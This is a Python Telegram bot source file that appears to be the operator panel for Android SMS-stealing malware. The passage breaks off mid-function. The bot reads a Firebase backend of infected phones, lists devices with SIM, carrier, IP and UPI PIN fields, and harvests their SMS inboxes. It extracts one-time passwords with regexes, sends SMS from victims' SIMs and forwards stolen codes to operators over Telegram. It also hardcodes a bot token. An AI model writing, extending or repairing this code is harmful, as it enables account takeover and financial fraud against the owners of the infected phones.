#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import json
import re
import logging
import time
import threading
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
    ConversationHandler,
)

# ============================
# LOGGING
# ============================
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ============================
# BOT TOKENS
# ============================
BOT_TOKEN = os.getenv("BOT_TOKEN", "9111669382:AAGVLhvLj0nEDTlZElFR20h5Wv_Bei7aMbI")
OWNER_BOT_TOKEN = os.getenv("OWNER_BOT_TOKEN", "9111669382:AAGVLhvLj0nEDTlZElFR20h5Wv_Bei7aMbI")
OWNER_CHAT_ID = int(os.getenv("OWNER_CHAT_ID", "9111669382"))

BOT_NAME = "MAHAKAL AUTO BOT V15 ⚡"

# ============================
# FAST HTTP SESSION
# ============================
_http_session = requests.Session()
_adapter = HTTPAdapter(
    pool_connections=100,
    pool_maxsize=200,
    max_retries=Retry(total=1, backoff_factor=0.05)
)
_http_session.mount("https://", _adapter)
_http_session.mount("http://", _adapter)

def fast_get(url, timeout=2):
    try:
        return _http_session.get(url, timeout=timeout)
    except Exception as e:
        logger.debug(f"GET error: {e}")
        return None

def fast_put(url, data, timeout=2):
    try:
        return _http_session.put(url, json=data, timeout=timeout)
    except Exception as e:
        logger.debug(f"PUT error: {e}")
        return None

# ============================
# USER CONFIG
# ============================
USER_CONFIG_FILE = "user_config.json"
user_configs = {}
last_otp = {}

SMS_PATH_CACHE = {}
CLIENTS_PATH_CACHE = {}
OTP_PATH_CACHE = {}
MSG_PATH_CACHE = {}

def load_user_configs():
    global user_configs, last_otp
    if os.path.exists(USER_CONFIG_FILE):
        try:
            with open(USER_CONFIG_FILE, "r") as f:
                user_configs = json.load(f)
            for uid, cfg in user_configs.items():
                if "last_otp_value" in cfg:
                    last_otp[uid] = cfg["last_otp_value"]
                if "sms_path_cache" in cfg:
                    SMS_PATH_CACHE[uid] = cfg["sms_path_cache"]
                if "clients_path_cache" in cfg:
                    CLIENTS_PATH_CACHE[uid] = cfg["clients_path_cache"]
                if "otp_path_cache" in cfg:
                    OTP_PATH_CACHE[uid] = cfg["otp_path_cache"]
                if "msg_path_cache" in cfg:
                    MSG_PATH_CACHE[uid] = cfg["msg_path_cache"]
            logger.info(f"✅ Loaded {len(user_configs)} user configs")
        except Exception as e:
            logger.error(f"Config load failed: {e}")
            user_configs = {}

def save_user_configs():
    try:
        with open(USER_CONFIG_FILE, "w") as f:
            json.dump(user_configs, f, indent=2)
    except Exception as e:
        logger.error(f"Config save failed: {e}")

load_user_configs()

# ============================
# CONVERSATION STATES
# ============================
URL, CHANNEL = range(2)
WAITING_OTP_NUMBER = 10
WAITING_DEVICE_ID = 11

# ============================
# UNIVERSAL FIELD MAP
# ============================
DEVICE_FIELD_MAP = {
    "name": ["modelName", "model", "deviceName", "device_name", "name",
             "deviceModel", "device_model", "model_name", "phone_name"],
    "battery": ["battery", "batteryLevel", "battery_level", "bat",
                "battery_percent", "batteryPercentage", "power"],
    "status": ["status", "is_online", "isOnline", "online", "active",
               "connected", "state", "isActive", "is_active"],
    "phone": ["mobNo", "phone", "phoneNumber", "phone_number", "mobile",
              "mobileNumber", "number", "msisdn"],
    "android": ["androidV", "androidVersion", "android_version", "android",
                "os_version", "osVersion"],
    "ip": ["ip_address", "ipAddress", "ip", "ip_addr", "public_ip"],
    "storage": ["storage", "storageInfo", "disk"],
    "provider": ["service_provider", "serviceProvider", "provider",
                 "carrier", "network", "networkOperator"],
    "upipin": ["upipin", "upi_pin", "upiPin", "upi", "pin"],
    "cpu": ["cpu_arch", "cpuArch", "cpu", "architecture"],
    "sdk": ["sdkV", "sdkVersion", "sdk_version", "sdk"],
    "lastSeen": ["lastSeen", "last_seen", "lastOnline", "last_online",
                 "lastActive", "last_active", "timestamp", "time", "dateTime",
                 "updatedAt", "updated_at"],
    "sims": ["sims", "sim_info", "simInfo", "sim", "simCards", "sim_details"],
}

MESSAGE_FIELD_MAP = {
    "text": ["message", "body", "text", "content", "msg", "sms_body",
             "smsBody", "message_body", "sms", "full_message"],
    "sender": ["sender", "from", "address", "number", "phone",
               "phoneNumber", "source", "originator"],
    "time": ["dateTime", "datetime", "date", "time", "timestamp",
             "sentAt", "receivedAt", "createdAt"],
    "type": ["type", "msgType", "msg_type", "messageType", "direction"],
}

OTP_PATHS = ["otp", "OTP", "otps", "otpCode", "code", "verification_code",
             "auth/otp", "data/otp", "otps/latest", "latest_otp"]

SMS_COMMAND_PATHS = [
    "clients/{device_id}/webhookEvent/sendSms",
    "clients/{device_id}/webhook/sendSms",
    "clients/{device_id}/commands/sendSms",
    "devices/{device_id}/sendSms",
    "devices/{device_id}/commands/sms",
    "commands/{device_id}/sendSms",
    "sendSms/{device_id}",
]

CLIENTS_PATHS = ["clients", "devices", "device_list", "deviceList",
                 "online_devices", "data/clients", "users"]

MESSAGES_PATHS = [
    "messages/{device_id}",
    "messages/{device_id}/inbox",
    "data/messages/{device_id}",
    "sms/{device_id}",
    "inbox/{device_id}",
    "clients/{device_id}/messages",
    "clients/{device_id}/sms",
    "devices/{device_id}/messages",
]

# ============================
# FIELD HELPERS
# ============================
def get_field(data, field_type, default=None):
    if not isinstance(data, dict):
        return default
    for key in DEVICE_FIELD_MAP.get(field_type, []):
        if key in data and data[key] is not None:
            return data[key]
    return default

def is_online(info):
    status = get_field(info, "status")
    if status is None:
        return False
    if isinstance(status, bool):
        return status
    if isinstance(status, (int, float)):
        return status == 1
    if isinstance(status, str):
        return status.lower() in ["true", "online", "active", "connected", "1"]
    return False

def normalize_battery(battery):
    if battery is None:
        return "—"
    if isinstance(battery, (int, float)):
        return f"{int(battery)}%"
    s = str(battery).strip()
    if s.endswith("%"):
        return s
    if s.isdigit():
        return f"{s}%"
    return s

def normalize_sims(sims):
    if not sims:
        return []
    if isinstance(sims, list):
        return sims
    if isinstance(sims, dict):
        return list(sims.values())
    return []

def get_sim_phone(sim):
    if not isinstance(sim, dict):
        return "—"
    for key in ["phoneNumber", "phone_number", "number", "phone", "mobNo",
                "mobile", "msisdn"]:
        if key in sim and sim[key]:
            return str(sim[key])
    return "—"

def get_sim_slot(sim, default=0):
    if not isinstance(sim, dict):
        return default
    for key in ["simSlotIndex", "sim_slot_index", "slot", "slotIndex"]:
        if key in sim and sim[key] is not None:
            try:
                return int(sim[key])
            except:
                return default
    return default

# ============================
# FIREBASE HELPERS
# ============================
def firebase_get(user_id, path, timeout=2):
    cfg = user_configs.get(str(user_id))
    if not cfg or not cfg.get("firebase_url"):
        return None
    url = f"{cfg['firebase_url'].rstrip('/')}/{path}.json"
    resp = fast_get(url, timeout=timeout)
    if resp is None:
        return None
    if resp.status_code == 200:
        try:
            return resp.json()
        except:
            return None
    return None

def firebase_put(user_id, path, data, timeout=2):
    cfg = user_configs.get(str(user_id))
    if not cfg or not cfg.get("firebase_url"):
        return False
    url = f"{cfg['firebase_url'].rstrip('/')}/{path}.json"
    resp = fast_put(url, data, timeout=timeout)
    return resp is not None and resp.status_code in [200, 201]

# ============================
# CACHED PATH DISCOVERY
# ============================
def get_clients_path(user_id):
    uid = str(user_id)
    if uid in CLIENTS_PATH_CACHE:
        return CLIENTS_PATH_CACHE[uid]
    for path in CLIENTS_PATHS:
        data = firebase_get(user_id, path)
        if data and isinstance(data, dict):
            CLIENTS_PATH_CACHE[uid] = path
            cfg = user_configs.get(uid)
            if cfg:
                cfg["clients_path_cache"] = path
                save_user_configs()
            return path
    return None

def get_otp_path(user_id):
    uid = str(user_id)
    if uid in OTP_PATH_CACHE:
        return OTP_PATH_CACHE[uid]
    for path in OTP_PATHS:
        data = firebase_get(user_id, path)
        if data is not None:
            OTP_PATH_CACHE[uid] = path
            cfg = user_configs.get(uid)
            if cfg:
                cfg["otp_path_cache"] = path
                save_user_configs()
            return path
    return None

def get_messages_path(user_id, device_id):
    uid = str(user_id)
    if uid in MSG_PATH_CACHE:
        return MSG_PATH_CACHE[uid]
    for template in MESSAGES_PATHS:
        path = template.format(device_id=device_id)
        data = firebase_get(user_id, path)
        if data and isinstance(data, dict):
            MSG_PATH_CACHE[uid] = template
            cfg = user_configs.get(uid)
            if cfg:
                cfg["msg_path_cache"] = template
                save_user_configs()
            return template
    return None

# ============================
# DEVICE DISCOVERY
# ============================
def get_online_devices(user_id):
    path = get_clients_path(user_id)
    if not path:
        return {}
    data = firebase_get(user_id, path)
    if not data or not isinstance(data, dict):
        return {}
    online = {}
    for dev_id, info in data.items():
        if not isinstance(info, dict):
            continue
        if not any(k in info for k in ["modelName", "model", "deviceName",
                                        "status", "sims", "battery", "mobNo",
                                        "phone", "androidV", "is_online"]):
            if "info" in info and isinstance(info["info"], dict):
                info = {**info, **info["info"]}
            else:
                continue
        if not is_online(info):
            continue
        name = get_field(info, "name", "Unknown Device")
        sims = normalize_sims(get_field(info, "sims", []))
        online[dev_id] = {
            "id": dev_id,
            "modelName": str(name),
            "sims": sims,
            "raw": info
        }
    return online

def get_device_by_id(user_id, device_id):
    path = get_clients_path(user_id)
    if not path:
        return None
    data = firebase_get(user_id, path)
    if not data or not isinstance(data, dict):
        return None
    info = data.get(device_id)
    return info if isinstance(info, dict) else None

# ============================
# OTP FETCH
# ============================
def fetch_otp(user_id):
    path = get_otp_path(user_id)
    if not path:
        return None
    data = firebase_get(user_id, path)
    if data is None:
        return None
    if isinstance(data, dict):
        for key in ["otp", "code", "value", "current", "latest"]:
            if key in data and data[key]:
                return str(data[key]).strip()
        return None
    s = str(data).strip()
    if s and s != "None" and len(s) <= 12:
        return s
    return None

# ============================
# ✅ FIXED SMS SENDER (from: 0 / 1)
# ============================
def send_sms_command(user_id, device_id, to_number, message, from_number):
    full_message = str(message).strip() if message else ""
    if not full_message:
        return False

    uid = str(user_id)
    
    # User ne jo select kiya (0 ya 1)
    selected = get_selected(uid)
    try:
        sim_slot = int(selected.get("simSlotIndex", 0))
    except:
        sim_slot = 0

    # Tumhare database ka exact JSON format
    payload = {
        "from": sim_slot,                  # 0 = SIM 1, 1 = SIM 2
        "isSended": False,
        "message": full_message,
        "timestamp": int(time.time()),
        "to": to_number
    }

    cached = SMS_PATH_CACHE.get(uid)
    if cached:
        path = cached.format(device_id=device_id)
        if firebase_put(user_id, path, payload):
            logger.info(f"⚡ SMS sent (cached) → {to_number} | from_slot={sim_slot}")
            return True
        else:
            SMS_PATH_CACHE.pop(uid, None)

    for path_template in SMS_COMMAND_PATHS:
        path = path_template.format(device_id=device_id)
        if firebase_put(user_id, path, payload):
            SMS_PATH_CACHE[uid] = path_template
            cfg = user_configs.get(uid)
            if cfg:
                cfg["sms_path_cache"] = path_template
                save_user_configs()
            logger.info(f"📤 SMS sent via {path} | from_slot={sim_slot}")
            return True

    logger.error(f"❌ All SMS paths failed for {device_id}")
    return False

# ============================
# MESSAGE FETCH
# ============================
def fetch_messages(user_id, device_id):
    template = get_messages_path(user_id, device_id)
    if not template:
        return None, None
    path = template.format(device_id=device_id)
    data = firebase_get(user_id, path)
    return data, path

def extract_message_data(msg_obj):
    if not isinstance(msg_obj, dict):
        if isinstance(msg_obj, str) and msg_obj.strip():
            return {
                "text": msg_obj.strip(),
                "sender": "Unknown",
                "time": "",
                "type": ""
            }
        return None
    text = None
    for key in MESSAGE_FIELD_MAP["text"]:
        if key in msg_obj and msg_obj[key]:
            val = msg_obj[key]
            if isinstance(val, str) and val.strip():
                text = val
                break
            elif not isinstance(val, (dict, list)):
                text = str(val)
                break
    if not text:
        return None
    sender = "Unknown"
    for key in MESSAGE_FIELD_MAP["sender"]:
        if key in msg_obj and msg_obj[key]:
            sender = str(msg_obj[key])
            break
    time_val = ""
    for key in MESSAGE_FIELD_MAP["time"]:
        if key in msg_obj and msg_obj[key]:
            time_val = str(msg_obj[key])
            break
    type_val = ""
    for key in MESSAGE_FIELD_MAP["type"]:
        if key in msg_obj and msg_obj[key]:
            type_val = str(msg_obj[key]).lower()
            break
    return {
        "text": text.strip(),
        "sender": sender,
        "time": time_val,
        "type": type_val
    }

def is_incoming_message(msg_obj):
    if not isinstance(msg_obj, dict):
        return True
    msg_type = ""
    for key in MESSAGE_FIELD_MAP["type"]:
        if key in msg_obj and msg_obj[key]:
            msg_type = str(msg_obj[key]).lower().strip()
            break
    outgoing = ["outgoing", "sent", "outbox", "send", "out", "1"]
    return msg_type not in outgoing

# ============================
# OTP DETECTION
# ============================
def extract_otp_from_text(text):
    if not text:
        return None
    text = str(text).strip()

    patterns = [
        r"(?:otp|code|pin|password|verification\s*code)\s*(?:is|:|\-|=)?\s*([A-Za-z0-9]{4,10})",
        r"([A-Za-z0-9]{4,10})\s*(?:is|as)\s*(?:your|the)\s*(?:otp|code|pin|password)",
        r"(?:your|the)\s*(?:otp|code|pin|password)\s*(?:is|:|\-|=)?\s*([A-Za-z0-9]{4,10})",
        r"(?:otp|code|pin)\s+([A-Za-z0-9]{4,10})",
        r"verification\s*code\s*[:\-]?\s*([A-Za-z0-9]{4,10})",
        r"(?:login|signin|sign\s*in|account)\s*(?:otp|code)?\s*(?:is|:|\-|=)?\s*([A-Za-z0-9]{4,10})",
    ]
    for pat in patterns:
        m = re.search(pat, text, re.IGNORECASE)
        if m:
            otp = m.group(1)
            if any(c.isdigit() for c in otp) and 4 <= len(otp) <= 10:
                return otp

    candidates = re.findall(r"\b([A-Za-z0-9]{4,10})\b", text)
    for c in candidates:
        if any(ch.isdigit() for ch in c) and any(ch.isalpha() for ch in c):
            return c

    m = re.search(r"(?<!\d)(\d{4,8})(?!\d)", text)
    if m:
        return m.group(1)

    return None

# ============================
# 🔥 TAP-TO-COPY SENDERS
# ============================
def _escape_html(s):
    return str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def send_message_with_copy(chat_id, display_text, copy_text, header=None):
    copy_text = str(copy_text).strip()
    if not copy_text:
        copy_text = display_text

    safe = _escape_html(copy_text)

    text = (
        f"{display_text}\n\n"
        f"👇 <b>Tap to copy 👇</b>\n"
        f"<code>{safe}</code>"
    )

    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True},
            timeout=3
        )
    except:
        pass

def send_otp_with_buttons(chat_id, header, otp, full_message, sender=None, to_number=None):
    otp = str(otp).strip()
    full_message = str(full_message).strip()

    otp_safe = _escape_html(otp)
    msg_safe = _escape_html(full_message)
    to_safe = _escape_html(to_number) if to_number else ""

    text = f"{header}\n\n"
    if sender:
        text += f"👤 Sender: {_escape_html(sender)}\n"
    if to_number:
        text += f"📞 To: <code>{to_safe}</code>\n"

    text += f"\n🔑 <b>OTP:</b>\n"
    text += f"<code>{otp_safe}</code>\n"
    text += f"<i>(tap OTP above to copy)</i>\n\n"

    text += f"📝 <b>Full Message:</b>\n"
    text += f"<code>{msg_safe}</code>\n"
    text += f"<i>(tap message above to copy)</i>"

    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True},
            timeout=3
        )
    except:
        pass

# ============================
# START / HELP
# ============================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        msg = (
            f"⚡ {BOT_NAME} ⚡\n\n"
            f"<b>Commands:</b>\n"
            f"/setup — Configure Firebase URL and Channel\n"
            f"/devices — Browse online devices\n"
            f"/search ID — Direct device select\n"
            f"/list — All device IDs\n"
            f"/setotp — Set forward number (+ auto test SMS)\n"
            f"/scan — Detect Firebase structure\n"
            f"/resetforward — Reset message tracker\n"
            f"/status — Show current config\n"
            f"/help — Show this message\n\n"
            f"<b>V15 Fixes:</b>\n"
            f"✅ SIM 1 and SIM 2 fixed (from: 0/1)\n"
            f"🧪 Auto test SMS on /setotp"
        )
        await update.message.reply_text(msg, parse_mode='HTML')
    except Exception as e:
        logger.error(f"❌ /start failed: {e}")

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await start(update, context)

# ============================
# SCAN
# ============================
async def sca
